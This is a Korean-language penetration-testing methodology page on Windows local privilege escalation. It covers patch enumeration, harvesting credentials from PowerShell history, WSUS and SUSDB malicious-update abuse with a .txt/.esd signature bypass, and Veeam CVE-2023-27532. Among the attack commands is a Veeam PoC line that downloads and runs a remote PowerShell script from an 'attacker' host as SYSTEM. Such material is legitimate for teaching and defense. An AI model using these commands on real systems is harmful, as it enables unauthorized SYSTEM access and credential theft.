# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Windows 로컬 권한 상승

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Windows 로컬 권한 상승 경로를 찾는 데 가장 유용한 도구:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

이 페이지에서는 몇 가지 기본 가이드의 일반적인 Windows 권한 상승 방법론을 한데 모았습니다.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> 실용적인 열거 절차에는 커뮤니티 워크숍과 체크리스트의 내용도 반영되어 있습니다.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> 과거의 공격 관련 자료에는 Windows 권한 상승에 관한 DerbyCon 발표도 포함됩니다.<sup>[[5]](#references)</sup>

간단히 검토하려면 [로컬 권한 상승 체크리스트](../checklist-windows-privilege-escalation.md)를 참고하세요.

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Windows 기본 이론

### <span class="translation-source-anchor" id="access-tokens"></span>액세스 토큰

**Windows 액세스 토큰이 무엇인지 모른다면 계속하기 전에 다음 페이지를 읽어 보세요:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL - DACL/SACL/ACE

**ACL - DACL/SACL/ACE에 대한 자세한 내용은 다음 페이지를 확인하세요:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>무결성 수준

**Windows의 무결성 수준이 무엇인지 모른다면 계속하기 전에 다음 페이지를 읽어 보세요:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Windows 보안 제어

Windows에는 **시스템 열거를 방해**하거나 실행 파일 실행을 막고, 심지어 **사용자의 활동을 탐지**할 수 있는 여러 요소가 있습니다. 권한 상승 열거를 시작하기 전에 다음 **페이지를** **읽고** 이러한 모든 **방어** **메커니즘을** **열거**해야 합니다:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

물리적으로 접근할 수 있다면 오프라인 UEFI NVRAM 수정이 부팅 전 DMA와 Windows `SYSTEM` 메모리 패치 체인으로 이어질 수도 있습니다:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>관리자 보호 / UIAccess 무음 권한 상승

`RAiLaunchAdminProcess`를 통해 실행된 UIAccess 프로세스는 AppInfo의 보안 경로 검사를 우회하면 프롬프트 없이 높은 IL에 도달하는 데 악용될 수 있습니다. 전용 UIAccess/관리자 보호 우회 절차는 여기에서 확인하세요:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

보안 데스크톱 접근성 레지스트리 전파는 임의의 SYSTEM 레지스트리 쓰기(RegPwn)에 악용될 수 있습니다:<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

최근 Windows 빌드에는 권한이 높은 로컬 NTLM 인증을 재사용된 SMB TCP 연결을 통해 반사하는 **임의 포트 SMB** LPE 경로도 도입되었습니다:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>시스템 정보

기존 PowerShell 세션에서 로컬 인벤토리를 수집하는 방법은 [.NET을 사용한 Windows 열거](../basic-powershell-for-pentesters/dotnet-enumeration.md)를 참조하세요. 다음 예제는 별도의 열거 실행 파일을 실행하지 않고 아래 점검 항목을 보완합니다.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>버전 정보 열거

Windows 버전에 알려진 취약점이 있는지 확인하세요(적용된 패치도 확인).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>버전 익스플로잇

이 [사이트](https://msrc.microsoft.com/update-guide/vulnerability)는 Microsoft 보안 취약점에 대한 자세한 정보를 찾는 데 유용합니다. 이 데이터베이스에는 4,700개가 넘는 보안 취약점이 등록되어 있어 Windows 환경이 **광범위한 공격 표면**을 제공한다는 점을 보여 줍니다.

**시스템에서**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_왓슨_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas에는 watson이 포함되어 있습니다)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — OS 빌드, 설치된 업데이트 및 해당 가능성이 있는 권고 항목을 조사합니다. 결과가 적용되는 것으로 판단하기 전에 정확한 제품과 이를 대체하는 업데이트를 확인하세요.

버전에 따라 달라지는 로컬 익스플로잇을 확인할 때는 OS 아키텍처뿐 아니라 **실행 중인 프로세스의 아키텍처**도 확인하세요. 64비트 Windows에서 32비트 프로세스는 [WOW64 파일 시스템 리디렉션](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector)의 영향을 받습니다. `%windir%\System32`는 일반적으로 32비트 시스템 디렉터리로 연결되며, `%windir%\Sysnative`는 해당 프로세스가 네이티브 시스템 디렉터리에 액세스할 수 있도록 합니다. 이 별칭은 64비트 프로세스에서는 사용할 수 없습니다. OS 빌드나 누락된 KB 후보만으로는 익스플로잇 가능성이 입증되지 않습니다. 실행 중인 빌드, 설치된 업데이트 또는 이를 대체하는 업데이트, 프로세스 아키텍처, 그리고 익스플로잇의 전제 조건을 해당 문제에 대한 [Microsoft 보안 공지](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032)와 비교하세요.

서비스 메모리 손상 사례는 [클라이언트가 제어하는 MIDI 공유 메모리 링 오프셋](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions)을 참조하세요. 게시된 스택 오프셋은 테스트된 빌드에만 적용됩니다. `LOCAL SERVICE` 권한에 도달하는 것과 이후 `SYSTEM` 권한을 얻기 위한 [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) 단계는 별개입니다.<sup>[[44]](#references)</sup>

**시스템 정보로 로컬에서**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**익스플로잇 GitHub 저장소:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>환경

환경 변수에 저장된 자격 증명이나 Juicy 정보가 있나요?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>PowerShell 기록

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

쓰기가 가능한 [PowerShell 프로필](../basic-powershell-for-pentesters/#powershell-profile-startup-injection)은 별도의 시작 시 실행 단서입니다. 이를 권한 상승으로 판단하기 전에 더 높은 권한의 사용자가 실제로 해당 프로필을 불러오는지 확인하세요.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>PowerShell 기록 파일

이 기능을 켜는 방법은 [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)에서 확인할 수 있습니다.

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts`는 예시일 뿐입니다. [PowerShell 기록 정책](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription)은 일반적으로 각 사용자의 Documents 폴더에 기록하지만, `OutputDirectory` 설정이나 `Start-Transcript -OutputDirectory`를 사용하면 파일을 공유 폴더나 숨겨진 폴더로 리디렉션할 수 있습니다. 기록 파일을 검토하기 전에 실제 출력 경로와 파일 ACL을 확인하세요. 기록에는 자격 증명을 포함해 명령 인수와 출력이 들어 있을 수 있습니다. 읽을 수 있는 트랜스크립트는 내용에 사용 가능한 상위 권한 ID가 드러나고, 해당 ID로 관련 컨텍스트에서 로그인할 수 있을 때만 단서가 됩니다.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>PowerShell 모듈 로깅

PowerShell 파이프라인 실행 세부 정보가 기록되며, 여기에는 실행된 명령, 명령 호출, 스크립트 일부가 포함됩니다. 하지만 전체 실행 세부 정보와 출력 결과가 모두 캡처되지는 않을 수 있습니다.

이 기능을 사용하려면 설명서의 "Transcript files" 섹션에 있는 안내를 따르고, **"Powershell Transcription"** 대신 **"Module Logging"** 을 선택하세요.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

PowerShell 로그에서 최근 이벤트 15개를 보려면 다음을 실행하세요.

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **스크립트 블록 로깅**

스크립트 실행 활동 전체와 전체 내용이 기록되므로, 코드 블록이 실행될 때마다 모두 문서화됩니다. 이 프로세스는 각 활동의 포괄적인 감사 추적을 보존하므로 포렌식 조사와 악의적인 동작 분석에 유용합니다. 실행 시점에 모든 활동을 문서화하여 프로세스에 대한 자세한 정보를 제공합니다.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

스크립트 블록의 로깅 이벤트는 Windows 이벤트 뷰어의 다음 경로에서 확인할 수 있습니다. **Application and Services Logs > Microsoft > Windows > PowerShell > Operational**.\
최근 이벤트 20개를 보려면 다음을 사용할 수 있습니다.

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>인터넷 설정

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>드라이브

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

앞서 제시된 안내에서는 위험을 다음과 같이 요약했습니다.

업데이트 요청에 http**S**가 아닌 http를 사용하면 시스템이 손상될 수 있습니다.

HTTP WSUS 엔드포인트는 업데이트 메타데이터 가로채기 가능성을 검토하기 위한 단서입니다. 악용 가능성은 클라이언트가 해당 WSUS 서버를 사용하는지, 공격자가 트래픽을 가로채거나 제어할 수 있는지, 그리고 클라이언트의 업데이트 신뢰 및 설치 정책에도 달려 있습니다. URL만으로는 코드 실행이 성립하지 않습니다. [Microsoft는 WSUS 메타데이터에 TLS를 사용할 것을 권장합니다](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

먼저 cmd에서 다음 명령을 실행하여 네트워크가 SSL을 사용하지 않는 WSUS 업데이트를 사용하는지 확인합니다.

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

또는 PowerShell에서 다음을 실행합니다.

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

다음과 같은 응답 중 하나를 받는다면:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

그리고 `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` 또는 `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"`의 값이 `1`이면.

원래 적용 가능성 설명은 다음과 같았습니다.

그렇다면 **악용할 수 있습니다.** 마지막 레지스트리 값이 0이면 WSUS 항목은 무시됩니다.

`UseWUServer`가 `1`이면 Windows Update에서 구성된 인트라넷 서비스를 사용합니다. 이는 HTTP 가로채기 경로의 전제 조건을 확인해 주지만, 가로채기나 악성 업데이트 수락 또는 권한 상승 설치가 가능하다는 것을 입증하지는 않습니다. `0`이면 해당 정책에서 이 특정 구성 WSUS 엔드포인트를 선택하지 않습니다.

이 취약점을 악용하려면 다음과 같은 도구를 사용할 수 있습니다. [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)- 이 도구들은 비 SSL WSUS 트래픽에 '가짜' 업데이트를 삽입하는 MiTM 무기화 익스플로잇 스크립트입니다.

여기에서 연구 내용을 확인하세요:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**전체 보고서는 여기에서 확인하세요**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
기본적으로 이 버그가 악용하는 취약점은 다음과 같습니다.

> 로컬 사용자 프록시를 수정할 수 있고 Windows 업데이트가 Internet Explorer 설정에 구성된 프록시를 사용한다면, [PyWSUS](https://github.com/GoSecure/pywsus)를 로컬에서 실행하여 자체 트래픽을 가로채고 자산에서 권한이 상승된 사용자로 코드를 실행할 수 있습니다.
>
> 또한 WSUS 서비스는 현재 사용자의 설정을 사용하므로 해당 사용자의 인증서 저장소도 사용합니다. WSUS 호스트 이름에 대한 자체 서명 인증서를 생성해 현재 사용자의 인증서 저장소에 추가하면 HTTP 및 HTTPS WSUS 트래픽을 모두 가로챌 수 있습니다. WSUS에는 인증서에 대해 최초 사용 시 신뢰 방식의 유효성 검사를 구현하는 HSTS 유사 메커니즘이 없습니다. 제시된 인증서가 사용자가 신뢰하는 인증서이고 호스트 이름이 올바르면 서비스에서 이를 수락합니다.

도구 [**WSUSpicious**](https://github.com/GoSecure/wsuspicious)를 사용해 이 취약점을 악용할 수 있습니다(도구가 공개된 후).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>WSUS 관리자 제어 업데이트

현재 ID에 WSUS 서버에서 업데이트를 **게시하고 승인할** 권한이 있는 경우 별도의 경로가 존재합니다. 서버의 `WSUS Administrators` 그룹에 대한 유효한 멤버십과 위임된 WSUS 권한을 확인한 다음, 승인된 업데이트를 받게 될 클라이언트 컴퓨터 그룹을 식별합니다. [Microsoft에서는 업데이트를 승인하려면 WSUS 관리자 권한이 필요하다고 규정하며](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), 그리고 [게시 신뢰 관계를 문서화합니다](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): 클라이언트는 로컬에 게시된 콘텐츠에 사용된 서명 인증서를 신뢰해야 합니다. 이 경로를 권한 상승 경로로 간주하기 전에 후보 업데이트에 서명이 있고 수락되는지, 대상에 적용 가능한지, 더 높은 권한 컨텍스트에서 설치되는지 확인하세요. HTTP `WUServer` 값이나 그룹 이름만으로는 이러한 조건이 성립한다고 볼 수 없습니다.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>SUSDB 사용자 지정 업데이트 악용: `.txt`/`.esd`를 통한 서명되지 않은 페이로드

이는 HTTP WSUS 연결을 가로채는 것과는 다른 신뢰 경계 실패입니다. 전제 조건은 사용자 지정 업데이트를 게시하고 승인할 수 있도록 **WSUS 데이터베이스(`SUSDB`)의 저장 프로시저**에 충분한 액세스 권한이 있는 것입니다. 실용적인 진입 경로 중 하나는 업스트림 WSUS 컴퓨터 계정을 별도의 `SUSDB` 호스팅 MSSQL 서버로 릴레이하는 것입니다. 정확한 전제 조건은 배포 환경에 따라 다릅니다. 따라서 SQL 관리자 권한이 있다고 가정하지 말고 먼저 `EXECUTE` 권한을 열거하세요.<sup>[[38]](#references)[[39]](#references)</sup>

WSUS 클라이언트 인증을 HTTP/8530에서 LDAP, SMB 또는 AD CS로 릴레이하는 별도의 공격 경로는 [NTLM 릴레이를 위한 WSUS HTTP 악용](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8)을 참조하세요.

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>외부 데이터베이스 릴레이 및 프로시저 권한 확인

WSUS가 외부 SQL Server를 사용하는 배포 환경에서는 먼저 WSUS 서버 계정으로 데이터베이스에 인증할 수 있는지, 그리고 NTLM 릴레이가 해당 리스너에 도달하는지 확인하세요. 직접 테이블 쓰기가 거부되더라도 서버의 SQL 역할을 통해 업데이트 게시 프로시저를 사용할 수 있을 수 있습니다. `UPDATE`를 사용한 `SUSDB` 직접 수정에 실패했다고 해서 게시가 차단된 것은 아닙니다. 사용자 지정 업데이트를 시도하기 전에 권한이 부여된 SQL 세션에서 유효 사용자 ID, 역할 멤버십, 프로시저 권한을 확인하세요.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

유효한 업데이트 메타데이터를 재구성할 때는 실제 프로시저 정의와 설치된 `SoftwareDistributionPackage.xsd`가 유용합니다. 번들 부모와 페이로드 자식에는 각각 `UpdateIdentity`(조각 유형 `1`), `LocalizedProperties`(`4`), `ExtendedProperties`(`2`)가 필요합니다. 각 `spImportUpdate` 호출에서 반환된 로컬 개정 ID를 기록하고, 번들 관계와 다이제스트, 크기, 콘텐츠 URL, 개정이 서로 일치하도록 유지하세요. 이는 상태를 유지하는 게시 워크플로이므로, 저장 프로시저 호출 한 번이 성공했다고 해서 클라이언트 측 실행이 입증되는 것은 아닙니다.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>업데이트 빌드, 대상 지정 및 승인

사용자 지정 업데이트 워크플로에서는 제한된 게시 API로 정식 WSUS 프로시저를 사용합니다. 주요 상태 전환은 다음과 같습니다.<sup>[[38]](#references)</sup>

| 단계 | 관련 저장 프로시저 |
| --- | --- |
| 업데이트 메타데이터 가져오기 | `spImportUpdate` |
| 필수 구성 요소, 지역화 및 확장 XML 조각 저장 | `spSaveXMLFragment` |
| 콘텐츠 다이제스트를 공격자가 제어하는 URL과 연결 | `spSetBatchURL` |
| 컴퓨터 그룹을 열거하거나 생성하고 클라이언트 추가 | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| 해당 그룹에 설치 승인 | `spDeployUpdate`와 `@actionID = 0` 및 `@isAssigned = 1` |

파일 이름, 다이제스트, 크기, `CommandLineInstallation` 처리기는 가져온 메타데이터와 조각 전반에서 서로 일치해야 합니다. 콘텐츠 URL과 대상 그룹을 지정한 후 최종 승인은 다음과 같은 형태입니다. 예시 GUID를 재사용하지 말고 새로운 업데이트, 그룹 및 배포 식별자를 사용하세요.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>확장 기반 서명 우회

WSUS는 일반적으로 임의의 서명되지 않은 실행 파일 콘텐츠를 거부합니다. `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` 하지만 .NET `VerifyFile` 경로는 제공된 파일 이름이 `.txt` 또는 `.esd`로 끝나면 인증서 확인 플래그를 false로 설정합니다. 따라서 해당 바이트가 텍스트이거나 정상적인 ESD 이미지인지 먼저 확인하지 않은 채 `CheckCertificateSignature`를 건너뜁니다. 따라서 변경되지 않은 PE 파일의 이름을 예를 들어 `payload.exe.txt`로 지정하면 콘텐츠 검증을 통과하고, 이후 업데이트의 명령줄 설치 처리기가 실행할 수 있습니다. 이는 서명 위조가 아니라 정책/유형 혼동 버그입니다.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>BITS 호환 스테이징 및 자동화

`spDeployUpdate`를 호출하면 WSUS가 등록된 콘텐츠를 가져옵니다. 원본 서버는 BITS의 HTTP 요구 사항을 충족해야 합니다. URL에 연결할 수 있는 것만으로는 충분하지 않습니다. 전송에는 초기 `HEAD`/`GET` 흐름과 바이트 범위 요청이 사용되기 때문입니다. Range를 지원하지 않는 서버에서는 BITS에 Range 프로토콜 헤더가 필요하다는 내용의 WSUS 동기화 `EventId=364`가 발생합니다.<sup>[[39]](#references)</sup>

연구용 PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious)는 가져오기/조각/URL/그룹/배포 체인에 필요한 SQL을 생성하고, 이를 실행하기 위한 수정된 MSSQL 클라이언트를 포함하며, 콘텐츠 스테이징용 `BitsWebServer.py`를 제공합니다. 최소한의 승인된 실험실 환경에서의 실행 명령은 다음과 같습니다.<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>무인 실행 및 재시도 지속성

클라이언트 측 상호작용은 정책에 따라 달라집니다. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates` `4 - Auto download and schedule install` 옵션을 선택하면, 승인된 업데이트가 설정된 일정에 따라 다운로드 및 설치되므로 사용자가 직접 선택할 필요가 없습니다. 테스트에서는 업데이트가 실패/미완료 상태로 남은 페이로드가 콜백 프로세스 종료 직후 다시 제공되었으므로, 재시도 동작이 반복적인 실행 지속성으로 이어질 수 있습니다. 클라이언트에 업데이트 실패 상태가 표시되므로 눈에 띄기 쉽습니다.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>탐지 및 보안 강화 지점

이 체인과 관련해 유용한 서버 및 클라이언트 측 점검 지점은 다음과 같습니다.<sup>[[39]](#references)</sup>

- `SUSDB`에서 `spCreateTargetGroup`, `spSetBatchURL`, `spDeployUpdate` 실행을 감사하고, 새 대상 그룹, 외부 콘텐츠 원본, `.txt`/`.esd` 업데이트 페이로드, 예상치 못한 주체(특히 컴퓨터 계정이 아닌 계정)가 수행한 배포를 조사하세요.
- `C:\Program Files\Update Services\LogFiles`에서 `ContentSyncAgent`, `FileVerified`, 철자가 잘못된 `FileVerficationFailed`, `EventId=364`를 확인하세요. 접미사를 신뢰하는 대신 페이로드 확장자 및 콘텐츠 매직 바이트를 기준으로 검증 기록을 대조하세요.
- Windows Update 설치가 반복적으로 실패하거나 재시도되는지, 그리고 `.txt` 또는 `.esd` 이름을 가진 콘텐츠에서 PE 실행이나 예상치 못한 자식 프로세스/네트워크 활동이 발생하는지 추적하세요.
- 지원되는 경우 데이터베이스 서비스에 인증용 확장 보호(Extended Protection for Authentication)를 적용하고, 데이터베이스 네트워크 접근을 WSUS 서버와 승인된 관리 시스템으로 제한하세요. 사용자 지정 업데이트 프로시저에 대한 `EXECUTE` 권한을 최소화하고 감사하세요.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>타사 자동 업데이트 프로그램 및 에이전트 IPC(로컬 권한 상승)

많은 엔터프라이즈 에이전트가 localhost IPC 인터페이스와 높은 권한의 업데이트 채널을 제공합니다. 등록 과정이 공격자 서버를 사용하도록 유도될 수 있고 업데이트 프로그램이 악성 루트 CA 또는 취약한 서명자 검증을 신뢰한다면, 로컬 사용자는 악성 MSI를 전달하여 SYSTEM 서비스가 설치하도록 할 수 있습니다. 일반화된 기법(Netskope stAgentSvc 체인 기반 – CVE-2025-0309)은 여기에서 확인하세요:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (TCP 9401을 통한 SYSTEM 권한 획득)

원래 버전별 설명과 정찰 메모는 다음과 같았습니다:

Veeam B&R < `11.0.1.1261`은 공격자가 제어하는 메시지를 처리하는 localhost 서비스를 **TCP/9401**에서 노출하여 **NT AUTHORITY\SYSTEM** 권한으로 임의 명령을 실행할 수 있습니다.<sup>[[12]](#references)</sup>

- **정찰**: 리스너와 버전을 확인합니다. 예: `netstat -ano | findstr 9401` 및 `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication과 Cloud Connect는 기본적으로 **TCP/9401**에서 핵심 백업 서비스를 사용합니다. [Veeam의 권고문](https://www.veeam.com/kb4424)은 백업 네트워크 경계 내에서 인증 없이 암호화된 구성 데이터베이스 자격 증명이 노출될 수 있다고 설명합니다. 별도의 공개 PoC는 **NT AUTHORITY\SYSTEM** 권한으로 명령을 실행하는 경로를 보여 줍니다.<sup>[[12]](#references)</sup> 서비스가 localhost 이외의 주소에 바인딩될 수 있으므로 실제 주소와 PID를 확인하세요.

- **정찰**: TCP/9401이 `Veeam.Backup.Service.exe`에 속하는지 확인한 다음, 설치된 제품과 패치 메타데이터를 살펴봅니다. `netstat -ano | findstr 9401` 및 `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`는 단서일 뿐, 완전한 패치 확인 방법은 아닙니다.
- **수정된 최소 버전**: Veeam은 **11a 빌드 11.0.1.1261 P20230227**과 **12 빌드 12.0.0.1420 P20230223**를 최초 수정 릴리스로 명시합니다. 이전 릴리스는 취약합니다. 네 부분으로 된 파일 버전만으로는 동일한 빌드 번호의 미패치 기본 빌드와 이후 패치를 구별할 수 없습니다. 경계 빌드가 수정되었다고 판단하기 전에 [공급업체 빌드 기록](https://www.veeam.com/kb2680)을 확인해 패치 식별자를 검증하세요.
- **익스플로잇**: `VeeamHax.exe`와 같은 PoC를 필요한 Veeam DLL과 함께 같은 디렉터리에 배치한 다음, 로컬 소켓을 통해 SYSTEM 페이로드를 트리거합니다:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

서비스가 명령을 SYSTEM 권한으로 실행합니다.

인용된 PoC는 추가 전제 조건이 충족될 때 SYSTEM 권한으로 명령을 실행할 수 있음을 보여 줍니다. 공급업체 권고문은 자격 증명 노출 문제를 설명합니다.

## KrbRelayUp

기본 환경에 대한 원래 설명은 다음과 같습니다:

